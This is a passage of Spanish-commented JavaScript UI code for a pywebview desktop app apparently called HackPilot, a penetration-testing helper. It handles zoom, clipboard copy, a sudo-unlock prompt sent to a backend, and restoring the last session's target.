  if(!e.ctrlKey) return;
  if(e.key==='+'||e.key==='='){ _zoom+=0.1; applyZoom(); e.preventDefault(); }
  else if(e.key==='-'||e.key==='_'){ _zoom-=0.1; applyZoom(); e.preventDefault(); }
  else if(e.key==='0'){ _zoom=1; applyZoom(); e.preventDefault(); }
});
document.addEventListener('wheel', e=>{ if(e.ctrlKey){ _zoom+=(e.deltaY<0?0.1:-0.1); applyZoom(); e.preventDefault(); } }, {passive:false});

// ---- nivel: botones ----
document.querySelectorAll('#lvl-sel .lv').forEach(b=>b.onclick=()=>setLevel(b.dataset.lv));

// ---- copiar/pegar en la terminal ----
function copyText(t){ try{ if(navigator.clipboard&&navigator.clipboard.writeText){ navigator.clipboard.writeText(t); return; } }catch(e){} const ta=document.createElement('textarea'); ta.value=t; ta.style.position='fixed'; ta.style.left='-9999px'; document.body.appendChild(ta); ta.select(); try{document.execCommand('copy');}catch(_){} ta.remove(); }
{ const c=$('#tt-copy'); if(c) c.onclick=()=>{ let t=String(window.getSelection()||''); if(!t) t=body.innerText; copyText(t); termLine('m','• copiado al portapapeles'+(String(window.getSelection()||'')?' (selección)':' (toda la salida)')); }; }

// ---- sudo: desbloquear con contraseña (se usa sudo -S, no se guarda ni se registra) ----
{ const sb=$('#tt-sudo'), row=$('#sudo-row'), inp=$('#sudo-pw');
  if(sb&&row&&inp){
    sb.onclick=()=>{ row.classList.toggle('hide'); if(!row.classList.contains('hide')) inp.focus(); };
    inp.addEventListener('keydown',e=>{ if(e.key==='Enter'){ const pw=inp.value; inp.value=''; row.classList.add('hide');
      if(hasBackend()&&api().unlock_sudo){ api().unlock_sudo(pw).then(r=>{
        if(r&&r.ok){ UI.sudoReady=true; termLine('m','• sudo desbloqueado (válido ~15 min)');
          if(UI.pendingSudoCmd){ const c=UI.pendingSudoCmd; UI.pendingSudoCmd=null; termLine('m','• ejecutando: '+c); runCmd(c); } }
        else { termLine('err','• no se pudo desbloquear sudo (¿contraseña incorrecta?)'); UI.pendingSudoCmd=null; }
      }); }
      else termLine('m','• (demo) sudo solo con backend'); }
      else if(e.key==='Escape'){ inp.value=''; row.classList.add('hide'); UI.pendingSudoCmd=null; } });
  }
}

// init
refreshPhases(); refreshProgress(); setLevel(UI.level);
termLine('m','✓ HackPilot v0.8.1 cargado — zoom A-/A+ (el % cambia arriba), arrastra los bordes cian para redimensionar, nivel: '+UI.level);
window.addEventListener('pywebviewready', ()=>{
  api().get_state().then(st=>{ if(st){ if(st.cwd){UI.cwd=st.cwd;ps.textContent=promptStr();} if(st.lhost){UI.lhost=st.lhost;} } });
  // restaurar la última sesión (el objetivo no se pierde al reabrir)
  if(api().last_session){ api().last_session().then(p=>{ if(p){ restoreSession(p); termLine('m','• sesión anterior restaurada: '+(p.name||p.ip||'')); } else loadNotes(); updateStatus(); }); }
  else { loadNotes(); updateStatus(); }
});
